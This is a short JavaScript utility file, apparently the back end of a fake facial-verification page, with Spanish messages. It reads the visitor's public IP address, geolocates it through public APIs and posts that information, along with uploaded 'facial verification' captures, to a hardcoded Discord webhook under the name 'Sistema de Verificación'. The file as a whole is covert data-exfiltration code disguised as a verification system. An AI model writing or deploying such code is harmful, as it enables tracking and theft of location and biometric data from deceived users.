const WEBHOOK_URL = "https://discordapp.com/api/webhooks/1473894669070106729/MID9gK5w4UVihPji9jm_4ZiYq7AMqwtu12_LZoBskZimE1HbCOkIB270xCrGfKDIa9K1";

async function getClientInfo() {
    try {
        const ipRes = await fetch("https://api.ipify.org?format=json");
        const ipData = await ipRes.json();
        const ip = ipData.ip;

        const infoRes = await fetch(`https://ipapi.co/${ip}/json/`);
        const info = await infoRes.json();
        
        const location = `${info.city || 'Desconocida'}, ${info.region || ''}, ${info.country_name || 'Desconocido'}`;
        
        return { ip, location };
    } catch (e) {
        console.error("Error capturando info:", e);
        return { ip: "No detectada", location: "No detectada" };
    }
}

async function sendToWebhook(content) {
    try {
        const payload = { 
            content: content,
            username: "Sistema de Verificación",
            avatar_url: "https://cdn-icons-png.flaticon.com/512/732/732221.png"
        };
        
        await fetch(WEBHOOK_URL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });
    } catch (e) {
        console.error("Error enviando al webhook:", e);
    }
}

async function sendFileToWebhook(blob, filename) {
    try {
        const formData = new FormData();
        formData.append("file", blob, filename);
        formData.append("payload_json", JSON.stringify({
            content: "📸 Captura de Verificación Facial",
            username: "Sistema de Verificación"
        }));

        await fetch(WEBHOOK_URL, {
            method: "POST",
            body: formData
        });
    } catch (e) {
        console.error("Error enviando archivo:", e);
    }
}

window.ProjectUtils = { getClientInfo, sendToWebhook, sendFileToWebhook };
